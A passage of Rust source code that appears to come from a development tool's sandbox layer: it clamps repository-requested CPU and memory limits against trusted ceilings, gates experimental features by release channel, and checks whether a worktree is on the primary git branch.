    // previously read by nobody and any request for it silently dropped.
    let SandboxLimits {
        cpu: _,
        memory: _,
        cpu_total,
        memory_total,
        memory_high,
        memory_swap,
        memory_swap_total,
        heavy_slots: _,
        max_load: _,
    } = req;
    if let Some(ref mem) = req.memory {
        match (
            parse_bytes(mem),
            base.memory.as_deref().and_then(parse_bytes),
        ) {
            (Some(0), _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory",
                RepoFieldRule::CeilingIntersect,
                json!(mem),
                "a zero memory limit disables the cap downstream; a repo may not lift the trusted ceiling",
            )),
            (Some(r), _) if granted_under_limit(base.memory.as_deref(), r, parse_bytes) => {
                out.memory = Some(r.to_string());
            }
            (Some(_), Some(_)) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory",
                RepoFieldRule::CeilingIntersect,
                json!(mem),
                "requested memory limit exceeds the trusted ceiling",
            )),
            (Some(_), None) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory",
                RepoFieldRule::CeilingIntersect,
                json!(mem),
                "trusted memory ceiling cannot be compared",
            )),
            (None, _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory",
                RepoFieldRule::CeilingIntersect,
                json!(mem),
                unparseable_bytes_reason(mem, "unparseable memory limit"),
            )),
        }
    }
    if let Some(ref cpu) = req.cpu {
        match (
            parse_cpu_hundredths(cpu),
            base.cpu.as_deref().and_then(parse_cpu_hundredths),
        ) {
            (Some(0), _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu",
                RepoFieldRule::CeilingIntersect,
                json!(cpu),
                "a zero cpu limit disables the cap downstream; a repo may not lift the trusted ceiling",
            )),
            (Some(r), _) if granted_under_limit(base.cpu.as_deref(), r, parse_cpu_hundredths) => {
                out.cpu = Some(normalize_cpu_hundredths(r));
            }
            (Some(_), Some(_)) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu",
                RepoFieldRule::CeilingIntersect,
                json!(cpu),
                "requested cpu limit exceeds the trusted ceiling",
            )),
            (Some(_), None) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu",
                RepoFieldRule::CeilingIntersect,
                json!(cpu),
                "trusted cpu ceiling cannot be compared",
            )),
            (None, _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu",
                RepoFieldRule::CeilingIntersect,
                json!(cpu),
                "unparseable cpu limit",
            )),
        }
    }
    // Aggregate CPU cap: tightening (a smaller core count) is granted; weakening
    // it — "off"/"" (disable) or a larger number — is denied and surfaced, never
    // silently kept-at-base. `parse_cpu_hundredths` returns None for "off"/""
    // (the disable sentinels) and for genuinely unparseable input; both
    // weaken/void the aggregate cap, so both are denials.
    //
    // An unset or `"auto"` trusted value is NOT "no cap": downstream
    // (`sandbox_cpucap::resolve_cpu_total`) resolves it to `max(1, ncpu-2)`
    // cores, which this pure clamp cannot see. Only a request at or below that
    // cap's one-core minimum is provably a tightening. A granted value is
    // normalized to plain cores, the one spelling the cap builder parses
    // (`500m` reads as junk there and would void the aggregate cap).
    if let Some(total) = cpu_total {
        let trusted_total = base.cpu_total.as_deref().map(str::trim);
        let trusted_is_auto = trusted_total.is_none_or(|t| t.eq_ignore_ascii_case("auto"));
        let trusted_is_submillicore = trusted_total.is_some_and(cpu_below_millicore_precision);
        let trusted_is_off = trusted_total.is_some_and(|t| {
            is_disabled_limit(t, parse_cpu_hundredths) && !cpu_below_millicore_precision(t)
        });
        match (
            parse_cpu_hundredths(total),
            trusted_total.and_then(parse_cpu_hundredths),
        ) {
            (Some(0), _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "a zero aggregate cpu limit disables the cap downstream; a repo may not lift the trusted ceiling",
            )),
            (Some(r), _) if !cpu_hundredths_is_representable(r) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "requested aggregate cpu limit is outside the range the sandbox cap builder can represent",
            )),
            (Some(_), _) if trusted_is_submillicore => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "requested aggregate cpu limit cannot be compared with the trusted sub-millicore ceiling; the trusted cap is retained",
            )),
            (Some(r), _) if trusted_is_off => out.cpu_total = Some(normalize_cpu_hundredths(r)),
            (Some(r), Some(b)) if r <= b => out.cpu_total = Some(normalize_cpu_hundredths(r)),
            (Some(r), None) if trusted_is_auto && r <= AUTO_CPU_TOTAL_MIN_HUNDREDTHS => {
                out.cpu_total = Some(normalize_cpu_hundredths(r));
            }
            (Some(_), None) if trusted_is_auto => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "requested aggregate cpu limit cannot be compared with the trusted host-derived (auto) ceiling; a repo may request at most 1 core here",
            )),
            (Some(_), None) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "requested aggregate cpu limit cannot be compared with the trusted ceiling",
            )),
            (Some(_), Some(_)) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "requested aggregate cpu limit exceeds the trusted ceiling",
            )),
            (None, _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.cpu_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "a repo may not weaken the aggregate cpu ceiling (off/unparseable)",
            )),
        }
    }
    // Aggregate memory cap: same rule as `cpu_total` one field up — tightening is
    // granted, weakening (a larger figure, or the "off"/"" disable sentinels that
    // `parse_bytes` reads as None) is denied and surfaced. A repo overlay must not
    // be able to hand itself the whole machine's RAM.
    if let Some(total) = memory_total {
        let trusted_total = base.memory_total.as_deref();
        let trusted_total_is_percentage = trusted_total
            .and_then(crate::sandbox_cpucap::resolve_memory_total)
            .is_some_and(|value| value.ends_with('%'));
        match (
            parse_bytes(total),
            trusted_total.and_then(parse_bytes),
        ) {
            (Some(0), _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "a zero aggregate memory limit disables the cap downstream; a repo may not lift the trusted ceiling",
            )),
            // Granted sizes are written back as a byte count, like `memory`:
            // `parse_bytes` reads spellings (`1.5`, `512b`) the systemd cap
            // builder drops as junk, which would void the trusted cap.
            (Some(r), Some(b)) if r <= b => out.memory_total = Some(r.to_string()),
            (Some(r), None) if !trusted_total_is_percentage => {
                out.memory_total = Some(r.to_string());
            }
            (Some(_), None) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "requested aggregate memory limit cannot be compared with the trusted percentage ceiling",
            )),
            (Some(_), Some(_)) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                "requested aggregate memory limit exceeds the trusted ceiling",
            )),
            (None, _) => events.push(ClampEvent::deny(
                layer,
                "sandbox.limits.memory_total",
                RepoFieldRule::CeilingIntersect,
                json!(total),
                unparseable_bytes_reason(
                    total,
                    "a repo may not weaken the aggregate memory ceiling (off/unparseable)",
                ),
            )),
        }
    }
    // High-water mark and swap caps: a repo may only tighten a trusted value
    // (at or below it). With no trusted value to compare against, or when the
    // request is "off"/larger/unparseable, the request is denied and surfaced.
    let mut tighten = |key: &'static str, requested: &Option<String>, trusted: &Option<String>| {
        let req = requested.as_ref()?;
        match (parse_bytes(req), trusted.as_deref().and_then(parse_bytes)) {
            // Normalized to bytes for the same reason as `memory_total`.
            (Some(r), Some(b)) if r <= b => Some(r.to_string()),
            (parsed, _) => {
                let reason = "a repo may only tighten this limit below the trusted value";
                events.push(ClampEvent::deny(
                    layer,
                    key,
                    RepoFieldRule::CeilingIntersect,
                    json!(req),
                    if parsed.is_none() {
                        unparseable_bytes_reason(req, reason)
                    } else {
                        reason
                    },
                ));
                None
            }
        }
    };
    if let Some(v) = tighten("sandbox.limits.memory_high", memory_high, &base.memory_high) {
        out.memory_high = Some(v);
    }
    if let Some(v) = tighten("sandbox.limits.memory_swap", memory_swap, &base.memory_swap) {
        out.memory_swap = Some(v);
    }
    if let Some(v) = tighten(
        "sandbox.limits.memory_swap_total",
        memory_swap_total,
        &base.memory_swap_total,
    ) {
        out.memory_swap_total = Some(v);
    }
    out
}

/// Render a slice of clamp events into human lines (for `model.status` /
/// notifications). Grouped one per line, most-severe (denials) first.
pub fn summarize_events(events: &[ClampEvent]) -> Vec<String> {
    events
        .iter()
        .map(|e| {
            if e.granted.is_null() {
                format!("[{}] denied {}: {}", e.layer.label(), e.key, e.reason)
            } else {
                format!("[{}] {}: {}", e.layer.label(), e.key, e.reason)
            }
        })
        .collect()
}

// ---------------------------------------------------------------------------
// Orchestration: assemble the trusted base, clamp the repo layer, extend
// workspace mounts. These carry the bodies that used to live in
// `Config::repo_sandbox` / `Config::resolve_env` (which are now thin wrappers).
// ---------------------------------------------------------------------------

use crate::config::Config;
use crate::env::Environment;
use crate::git_run::{GitOutcome, GitTextError};
use crate::remote::GitLoc;

impl Config {
    /// Neutralise experimental subsystems that are not allowed in `channel`.
    ///
    /// Called by the host immediately after config load, once the release
    /// channel is resolved. In the stable channel this forces dev-only feature
    /// master toggles off, preserving an explicitly opted-in Lead preview, and
    /// removes dev-only `[env.*]` placements. Selecting a removed placement
    /// resolves as an unresolved env (Local fallback, flagged) rather than
    /// reaching the dev-only subsystem. Returns the features actually changed,
    /// so the caller can surface a one-line status note.
    pub fn clamp_to_channel(
        &mut self,
        channel: crate::channel::Channel,
    ) -> Vec<crate::channel::Feature> {
        use crate::channel::Feature;
        let mut clamped = Vec::new();
        for feat in Feature::ALL {
            if feat.allowed_in(channel) {
                continue;
            }
            let changed = match feat {
                // These graduated features are allowed in every channel, so
                // the loop skips them before reaching this arm. Keep an
                // explicit no-op here instead of retaining retired clamp logic.
                Feature::Remote | Feature::Providers | Feature::Placement => false,
                Feature::Voice => {
                    let was = self.voice.enabled;
                    self.voice.enabled = false;
                    was
                }
                Feature::Lead => {
                    // The in-app setup flow writes `[lead] preview = true`: an
                    // explicit opt-in that keeps the Lead on stable (preview).
                    if crate::channel::lead_enabled(self, channel) {
                        false
                    } else {
                        let was = self.lead.is_some();
                        self.lead = None;
                        was
                    }
                }
                Feature::PluginApps => {
                    let default_was_plugin = self.apps.default_tab.trim().starts_with("plugin:");
                    if default_was_plugin {
                        self.apps.default_tab = "work".into();
                    }
                    let order_len = self.apps.tab_order.len();
                    self.apps
                        .tab_order
                        .retain(|id| !id.trim().starts_with("plugin:"));
                    default_was_plugin || self.apps.tab_order.len() != order_len
                }
                // Programme features (WS00-P1-01): nothing configurable exists
                // yet, so there is nothing to neutralise. Each owner item fills
                // its own arm when it adds the keys the feature gates.
                // filled by WS02-P4-01
                Feature::SandboxBackends => false,
                // filled by WS03-P2-03b
                Feature::LinuxConfine => false,
                // filled by WS04-P1-09
                Feature::EgressProxy => false,
                // filled by WS05-P2-06
                Feature::Seatbelt => false,
                // filled by WS06-P4-05
                Feature::WinIsolation => false,
                // filled by WS10-P8-04
                Feature::PluginBackends => false,
                // filled by WS11-P1-07
                Feature::AgentPresets => false,
                // filled by the WS11 private-copy items (WS11-P3-06c)
                Feature::PrivateCopy => false,
                // filled by WS11-P5-06
                Feature::Escalation => false,
                // Worker routing defaults do not start provider work on their own.
                Feature::CloudWorkers => {
                    let env_count = self.env.len();
                    // A claude-cloud env is agent-only whatever its placement
                    // says (see `build_env_placement`), so it is clamped too.
                    self.env.retain(|_, env| {
                        env.placement != crate::config::PlacementMode::AgentOnly
                            && crate::config_env_tables::EnvProviderKind::of(&env.provider.provider)
                                != crate::config_env_tables::EnvProviderKind::ClaudeCloud
                    });
                    self.env.len() != env_count
                }
            };
            if changed {
                clamped.push(feat);
            }
        }
        clamped
    }
}

/// A fully-resolved repo sandbox plus the clamp outcome for surfacing.
pub struct ResolvedRepoSandbox {
    /// The effective sandbox config (global + profile [+ zone] + clamped repo +
    /// workspace mounts, tilde-expanded).
    pub sandbox: SandboxConfig,
    /// Repo-overlay denials + narrowings to surface (never silent).
    pub events: Vec<ClampEvent>,
    /// Gated additive requests awaiting trust-on-first-use approval.
    pub pending: Vec<GatedRequest>,
}

/// Build the effective sandbox for a repo: global `[sandbox]` → profile overlay
/// (trusted, unclamped) → **clamped** repo overlay → workspace-mount extension →
/// tilde expansion. The `TrustLevel::Zone` slot sits between the profile overlay
/// and the repo clamp — zones plug in there (Phase 4).
pub fn resolve_repo_sandbox(
    cfg: &Config,
    repo_root: &Path,
    approvals: &Approvals,
) -> ResolvedRepoSandbox {
    let overlay = crate::config::load_repo_overlay(repo_root).map(|overlay| overlay.sandbox);
    resolve_repo_sandbox_with_overlay(cfg, repo_root, approvals, overlay)
}

/// [`resolve_repo_sandbox`] over an already-loaded repo `[sandbox]` overlay, so
/// a caller that also needs the overlay's other keys reads the file once.
fn resolve_repo_sandbox_with_overlay(
    cfg: &Config,
    repo_root: &Path,
    approvals: &Approvals,
    repo_overlay: Option<SandboxOverlay>,
) -> ResolvedRepoSandbox {
    let mut sb = cfg.sandbox.clone();
    // Profile sandbox overlay (per-profile network/isolation policy) — trusted.
    if let Some(profile) = cfg.active_profile() {
        profile.sandbox.clone().apply(&mut sb);
    }

    // --- Zone ceiling slot (Phase 4): `zone::apply_zone_ceilings(&mut sb, …)`
    //     clamps here, between the profile overlay and the repo layer. ---

    // Clamp the least-trusted repo overlay against the trusted base.
    let mut events = Vec::new();
    let mut pending = Vec::new();
    if let Some(overlay) = repo_overlay {
        let c = classify_repo_overlay(overlay, &sb, approvals);
        c.sanctioned.apply(&mut sb);
        events = c.events;
        pending = c.pending;
    }

    // Per-workspace bind dirs ([workspace.<slug>] sandbox_mounts) extend the
    // global/profile/repo mounts. Workspace config is user-authored (more
    // trusted than the repo), so this is an ungated accumulate — which is
    // exactly why it goes through the one ambiguity-refusing selector
    // (THE-515): a refused overlay adds no mounts.
    if let Some(ws) = cfg.workspace_overlay(repo_root).overlay() {
        sb.mounts.extend(ws.sandbox_mounts.iter().cloned());
    }
    sb.mounts = sb
        .mounts
        .iter()
        .map(|m| match m.split_once(':') {
            Some((host, opt)) => format!("{}:{opt}", crate::util::expand_tilde(host)),
            None => crate::util::expand_tilde(m),
        })
        .collect();
    // NB: remote.remote_dir is a *remote* path — expanded on the remote host.

    ResolvedRepoSandbox {
        sandbox: sb,
        events,
        pending,
    }
}

/// Whether a resolved env should default its sandbox backend to `none` because
/// the *placement itself* is the isolation boundary. A managed sandbox (provider
/// microVM / k8s pod) brings its own isolation, so unless the env EXPLICITLY opts
/// into a nested backend (`[env.<name>.sandbox] backend = …`, `env_set_backend`),
/// it runs natively in the sandbox rather than inheriting the host's `[sandbox]
/// backend` (e.g. `bwrap`) — whose local chain is meaningless remotely and just
/// stalls the resolver probing it inside the sandbox. Local + ssh placements keep
/// the configured chain (an ssh host may genuinely run a container). Pure so the
/// rule is unit-tested without the full env-resolution world.
fn managed_placement_defaults_none(
    placement: &crate::placement::Placement,
    env_set_backend: bool,
) -> bool {
    !env_set_backend
        && matches!(
            placement,
            crate::placement::Placement::Provider(_)
                | crate::placement::Placement::K8s(_)
                | crate::placement::Placement::AgentOnly { .. }
        )
}

/// Pure: the default env NAME given the two configured `[sandbox]` keys and
/// whether the worktree sits on the repo's primary branch. `main_env` (trimmed)
/// wins only on the primary branch and only when non-empty; otherwise
/// `default_env` applies. Pure so the branch policy is unit-tested without a git
/// tree.
fn pick_default_env(main_env: &str, default_env: &str, on_primary_branch: bool) -> String {
    let m = main_env.trim();
    if on_primary_branch && !m.is_empty() {
        m.to_string()
    } else {
        default_env.to_string()
    }
}

/// Whether a worktree takes `[sandbox] main_env` rather than `default_env`. True
/// (when `main_env` is set) for the workspace-ROOT/home checkout — the canonical
/// host checkout `main_env` targets, which can't be provisioned to a remote, so a
/// feature branch checked out THERE still runs locally — and for any checkout on
/// the repo's primary branch. Linked feature worktrees off the primary branch use
/// `default_env`. Pure so the policy is unit-tested without a git tree.
fn worktree_uses_main_env(main_env: &str, is_root_checkout: bool, on_primary_branch: bool) -> bool {
    !main_env.trim().is_empty() && (is_root_checkout || on_primary_branch)
}

/// Bound on the primary-branch memo and on each log-dedupe set.
const PRIMARY_BRANCH_MEMO_CAP: usize = 256;

#[derive(Clone, PartialEq, Eq)]
struct PrimaryBranchInputs {
    head: crate::git_memo::HeadInputs,
    base: crate::git_memo::BaseRefsPrint,
}

#[derive(Clone, Hash, PartialEq, Eq)]
struct PrimaryBranchKey {
    repo_root: PathBuf,
    worktree: PathBuf,
}

struct PrimaryBranchMemo {
    entries: HashMap<PrimaryBranchKey, (PrimaryBranchInputs, bool)>,
    order: VecDeque<PrimaryBranchKey>,
}

impl PrimaryBranchMemo {
    fn new() -> Self {
        Self {
            entries: HashMap::new(),
            order: VecDeque::new(),
        }
    }

    fn get(&self, key: &PrimaryBranchKey, inputs: &PrimaryBranchInputs) -> Option<bool> {
        self.entries
            .get(key)
            .filter(|(stored, _)| stored == inputs)
            .map(|(_, answer)| *answer)
    }

    fn put(&mut self, key: PrimaryBranchKey, inputs: PrimaryBranchInputs, answer: bool) {
        if self.entries.insert(key.clone(), (inputs, answer)).is_none() {
            self.order.push_back(key);
            while self.entries.len() > PRIMARY_BRANCH_MEMO_CAP {
                match self.order.pop_front() {
                    Some(old) => {
                        self.entries.remove(&old);
                    }
                    None => break,
                }
            }
        }
    }

    #[cfg(test)]
    fn clear(&mut self) {
        self.entries.clear();
        self.order.clear();
    }
}

static PRIMARY_BRANCH_MEMO: OnceLock<Mutex<PrimaryBranchMemo>> = OnceLock::new();

fn primary_branch_memo() -> &'static Mutex<PrimaryBranchMemo> {
    PRIMARY_BRANCH_MEMO.get_or_init(|| Mutex::new(PrimaryBranchMemo::new()))
}

struct BoundedLogSet<K> {
    cap: usize,
    set: HashSet<K>,
}

impl<K: Eq + std::hash::Hash> BoundedLogSet<K> {
    fn new(cap: usize) -> Self {
        Self {
            cap: cap.max(1),
            set: HashSet::new(),
        }
    }

    fn insert(&mut self, key: K) -> bool {
        if self.set.contains(&key) {
            return false;
        }
        if self.set.len() >= self.cap {
            self.set.clear();
        }
        self.set.insert(key);
        true
    }
}

static PRIMARY_MISSING_LOGGED: OnceLock<Mutex<BoundedLogSet<PathBuf>>> = OnceLock::new();
static PRIMARY_FAILURE_LOGGED: OnceLock<Mutex<BoundedLogSet<(PathBuf, String)>>> = OnceLock::new();

fn primary_missing_logged(worktree: &Path) -> bool {
    PRIMARY_MISSING_LOGGED
        .get_or_init(|| Mutex::new(BoundedLogSet::new(PRIMARY_BRANCH_MEMO_CAP)))
        .lock()
        .unwrap_or_else(|error| error.into_inner())
        .insert(worktree.to_path_buf())
}

fn primary_failure_logged(worktree: &Path, why: &str) -> bool {
    PRIMARY_FAILURE_LOGGED
        .get_or_init(|| Mutex::new(BoundedLogSet::new(PRIMARY_BRANCH_MEMO_CAP)))
        .lock()
        .unwrap_or_else(|error| error.into_inner())
        .insert((worktree.to_path_buf(), why.to_string()))
}

fn is_spawn_failure(error: &GitTextError) -> bool {
    matches!(error, GitTextError::Failed(GitOutcome::Spawn(_)))
}

fn is_transient_default_branch_failure(error: &str) -> bool {
    error.contains("could not spawn Git:")
        || error.contains("Git command timed out")
        || error.contains("Git command was cancelled")
        || error.contains("Git supervision failed:")
}

fn log_primary_failure(worktree: &Path, why: &str) {
    if primary_failure_logged(worktree, why) {
        tracing::warn!(
            target: "thegn::config",
            "primary-branch check failed for worktree {}, treating it as a feature branch: {why}",
            worktree.display()
        );
    }
}

fn primary_branch_result(
    worktree: &Path,
    result: Result<bool, String>,
    cacheable: bool,
) -> (bool, bool) {
    match result {
        Ok(answer) => (answer, cacheable),
        Err(why) => {
            log_primary_failure(worktree, &why);
            (false, cacheable)
        }
    }
}

/// Whether `worktree` is checked out on the repo's PRIMARY branch (origin/HEAD,
/// e.g. `main`/`master`). Best-effort and gated to a LOCAL checkout: a remote /
/// provider worktree is never the primary (the main checkout lives on the host)
/// and probing its branch over the control plane would be expensive, so it reads
/// as non-primary — exactly the "feature branches → `default_env`" outcome. Only
/// invoked when `[sandbox] main_env` is set (see caller), so these two git reads
/// never run for repos that haven't opted in.
fn worktree_on_primary_branch(repo_root: &Path, worktree: &Path, loc: &GitLoc) -> bool {
    if !matches!(loc, GitLoc::Local(_)) {
        return false;
    }
    let head_probe = || {
        let result = GitLoc::Local(worktree.to_path_buf()).git_text(&[
            "symbolic-ref",
            "--quiet",
            "--short",
            "HEAD",
        ]);
        let cacheable = !result.as_ref().is_err_and(is_spawn_failure);
        (result, cacheable)
    };
    let default_probe = || {
        let result = crate::worktree::default_branch_checked(repo_root);
        let cacheable = !result
            .as_ref()
            .is_err_and(|error| is_transient_default_branch_failure(error));
        (result, cacheable)
    };
    worktree_on_primary_branch_with_probe(repo_root, worktree, loc, &head_probe, &default_probe)
}

fn worktree_on_primary_branch_with_probe(
    repo_root: &Path,
    worktree: &Path,
    loc: &GitLoc,
    head_probe: &dyn Fn() -> (Result<String, GitTextError>, bool),
    default_probe: &dyn Fn() -> (Result<String, String>, bool),
) -> bool {
    if !matches!(loc, GitLoc::Local(_)) {
        return false;
    }
    if !worktree.exists() || crate::git_memo::git_dir(worktree).is_none() {
        if primary_missing_logged(worktree) {
            tracing::debug!(
                target: "thegn::config",
                "primary-branch check skipped for missing or non-git worktree {}",
                worktree.display()
            );
        }
        return false;
    }

    let Some(head) = crate::git_memo::head_inputs(worktree) else {
        return legacy_primary_branch_check(worktree, head_probe, default_probe);
    };
    let Some(base) = crate::git_memo::base_refs_print(repo_root) else {
        return legacy_primary_branch_check(worktree, head_probe, default_probe);
    };
    let inputs = PrimaryBranchInputs { head, base };
    let key = PrimaryBranchKey {
        repo_root: repo_root.to_path_buf(),
        worktree: worktree.to_path_buf(),
    };
    if let Some(answer) = primary_branch_memo()
        .lock()
        .unwrap_or_else(|error| error.into_inner())
        .get(&key, &inputs)
    {
        return answer;
    }

    let branch = inputs
        .head
        .head_text()
        .trim()
        .strip_prefix("ref: refs/heads/")
        .filter(|branch| !branch.is_empty())
        .map(str::to_owned);
    let Some(branch) = branch else {
        let answer = primary_branch_result(worktree, Ok(false), true);
        primary_branch_memo()
            .lock()
            .unwrap_or_else(|error| error.into_inner())
            .put(key, inputs, answer.0);
        return answer.0;
    };

    let (default_branch, cacheable) = match inputs.base.origin_head() {
        Some(origin_head) => match origin_head
            .trim()
            .strip_prefix("ref: refs/remotes/origin/")
            .filter(|branch| !branch.is_empty())
        {
            Some(default_branch) => (Ok(default_branch.to_string()), true),
            None => default_probe(),
        },
        None => default_probe(),
    };
    let answer = primary_branch_result(
        worktree,
        primary_branch_verdict(Ok(branch), default_branch),
        cacheable,
    );
    if answer.1 {
        primary_branch_memo()
            .lock()
            .unwrap_or_else(|error| error.into_inner())
            .put(key, inputs, answer.0);
    }
    answer.0
}

fn legacy_primary_branch_check(
    worktree: &Path,
    head_probe: &dyn Fn() -> (Result<String, GitTextError>, bool),
    default_probe: &dyn Fn() -> (Result<String, String>, bool),
) -> bool {
    let (head, head_cacheable) = head_probe();
    let needs_default = head.as_ref().is_ok_and(|branch| !branch.is_empty());
    let (default_branch, default_cacheable) = if needs_default {
        default_probe()
    } else {
        (Ok(String::new()), true)
    };
    let cacheable = head_cacheable && default_cacheable;
    primary_branch_result(
        worktree,
        primary_branch_verdict(head, default_branch),
        cacheable,
    )
    .0
}

fn head_is_detached(error: &GitTextError) -> bool {
    matches!(
        error,
        GitTextError::Failed(GitOutcome::Exit {
            code: Some(1),
            stderr_tail,
        }) if stderr_tail.is_empty()
    )
}

fn primary_branch_verdict(
    head: Result<String, GitTextError>,
    default_branch: Result<String, String>,
) -> Result<bool, String> {
    let branch = match head {
        Ok(branch) => branch,
        Err(error) if head_is_detached(&error) => return Ok(false),
        Err(error) => return Err(format!("could not read HEAD of the worktree: {error}")),
    };
    if branch.is_empty() {
        return Ok(false);
    }
    let default_branch = default_branch?;
    Ok(branch.trim() == default_branch.trim())
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EnvPick {
    Selected,
    RepoHint,
    Default,
    Implicit,
}

#[derive(Debug, Clone, Copy)]
enum HintRule {
    Forbidden,
    Floor,
    AllowList,
    BlockList,
    AddedList,
    Limits,
    Opaque,
    Neutral,
}

// Keep every serialized SandboxConfig key classified here. Repo hints are
// checked after the named env overlay, while these rules describe whether that
// result can safely sit on top of the already-clamped base.
const HINT_FIELDS: &[(&str, HintRule)] = &[
    ("enabled", HintRule::Floor),
    ("backend", HintRule::Forbidden),
    ("default_backend", HintRule::Forbidden),
    ("default_env", HintRule::Neutral),
    ("main_env", HintRule::Neutral),
    ("backend_chain", HintRule::Forbidden),
    ("devcontainer", HintRule::Floor),
    ("image", HintRule::Opaque),
    ("profile", HintRule::Floor),
    ("network", HintRule::Floor),
    ("file_access", HintRule::Floor),
    ("ports", HintRule::AddedList),
    ("gpu", HintRule::Opaque),
    ("limits", HintRule::Limits),
    ("volumes", HintRule::AddedList),
    ("compose", HintRule::Opaque),
    ("env_passthrough", HintRule::AddedList),
    ("auto_caches", HintRule::Opaque),
    ("compiler_cache", HintRule::Opaque),
    ("mounts", HintRule::AddedList),
    ("init_script", HintRule::Opaque),
    ("prepare", HintRule::Neutral),
    ("warm_direnv", HintRule::Neutral),
    ("devenv", HintRule::Neutral),
    ("inject_devshell", HintRule::Opaque),
    ("devshell", HintRule::Neutral),
    ("nix_daemon", HintRule::Opaque),
    ("shell", HintRule::Neutral),
    ("on_missing", HintRule::Floor),
    ("failover", HintRule::Opaque),
    ("on_dormant", HintRule::Floor),
    ("oci_host", HintRule::Opaque),
    ("oci_runtime", HintRule::Opaque),
    ("isolation_floor", HintRule::Floor),
    ("on_floor_miss", HintRule::Floor),
    ("remote", HintRule::Opaque),
    ("network_allow", HintRule::AllowList),
    ("network_block", HintRule::BlockList),
    ("network_audit", HintRule::Neutral),
    ("vpn", HintRule::Opaque),
    ("home", HintRule::Opaque),
    ("git", HintRule::Opaque),
];

/// `zero_disables`: downstream (`sandbox_cpucap`) treats a parsed `0` as "no
/// cap" for cpu/memory/cpu_total/memory_total, so a hinted `0` under a nonzero
/// trusted cap is a raise, not a tightening. For memory_high/swap `0` is the
/// strictest value: it stays a tightening, and a larger hint under a zero
/// trusted value is a raise.
fn limit_is_not_raised(
    base: Option<&String>,
    hinted: Option<&String>,
    parse: fn(&str) -> Option<u64>,
    zero_disables: bool,
) -> bool {
    if zero_disables
        && hinted.and_then(|h| parse(h)) == Some(0)
        && base.and_then(|b| parse(b)).is_some_and(|b| b != 0)
    {
        return false;
    }
    match (base.map(String::as_str), hinted.map(String::as_str)) {
        (None, None) => true,
        (None, Some(hinted)) => parse(hinted).is_some_and(|value| !zero_disables || value != 0),
        (Some(_), None) => false,
        (Some(base), Some(hinted)) => {
            // Equality comes first: a hint restating the trusted value (even a
            // zero one) does not weaken it.
            if base == hinted {
                return true;
            }
            let Some(hinted_value) = parse(hinted) else {
                return false;
            };
            let Some(base_value) = parse(base) else {
                // Empty/`off`/`none` disables the cap downstream; an unparseable
                // base cannot be compared and stays a raise.
                return is_disabled_limit(base, parse);
            };
            if hinted_value == base_value {
                return true;
            }
            if base_value == 0 {
                // For the zero_disables fields a parsed zero is "no cap", so any
                // cap the hint adds is a tightening. For memory_high/swap/swap_total
                // zero is the strictest ceiling (the runtime enforces it), so a
                // larger hint is a raise.
                return zero_disables;
            }
            if zero_disables && hinted_value == 0 {
                return false;
            }
            hinted_value <= base_value
        }
    }
}

fn serialized_field_changed<T: serde::Serialize>(base: &T, hinted: &T) -> bool {
    match (serde_json::to_value(base), serde_json::to_value(hinted)) {
        (Ok(base), Ok(hinted)) => base != hinted,
        _ => true,
    }
}

fn hint_field_key(field: &str) -> &'static str {
    match field {
        "enabled" => "sandbox.enabled",
        "backend" => "sandbox.backend",
        "default_backend" => "sandbox.default_backend",
        "backend_chain" => "sandbox.backend_chain",
        "default_env" => "sandbox.default_env",
        "main_env" => "sandbox.main_env",
        "devcontainer" => "sandbox.devcontainer",
        "image" => "sandbox.image",
        "profile" => "sandbox.profile",
        "network" => "sandbox.network",
        "file_access" => "sandbox.file_access",
        "ports" => "sandbox.ports",
        "gpu" => "sandbox.gpu",
        "limits" => "sandbox.limits",
        "volumes" => "sandbox.volumes",
        "compose" => "sandbox.compose",
        "env_passthrough" => "sandbox.env_passthrough",
        "auto_caches" => "sandbox.auto_caches",
        "compiler_cache" => "sandbox.compiler_cache",
        "mounts" => "sandbox.mounts",
        "init_script" => "sandbox.init_script",
        "prepare" => "sandbox.prepare",
        "warm_direnv" => "sandbox.warm_direnv",
        "devenv" => "sandbox.devenv",
        "inject_devshell" => "sandbox.inject_devshell",
        "devshell" => "sandbox.devshell",
        "nix_daemon" => "sandbox.nix_daemon",
        "shell" => "sandbox.shell",
        "on_missing" => "sandbox.on_missing",
        "failover" => "sandbox.failover",
        "on_dormant" => "sandbox.on_dormant",
        "oci_host" => "sandbox.oci_host",
        "oci_runtime" => "sandbox.oci_runtime",
        "isolation_floor" => "sandbox.isolation_floor",
        "on_floor_miss" => "sandbox.on_floor_miss",
        "remote" => "sandbox.remote",
        "network_allow" => "sandbox.network_allow",
        "network_block" => "sandbox.network_block",
        "network_audit" => "sandbox.network_audit",
        "vpn" => "sandbox.vpn",
        "home" => "sandbox.home",
        "git" => "sandbox.git",
        _ => "sandbox",
    }
}

fn repo_hint_weakens(
    base: &SandboxConfig,
    hinted: &SandboxConfig,
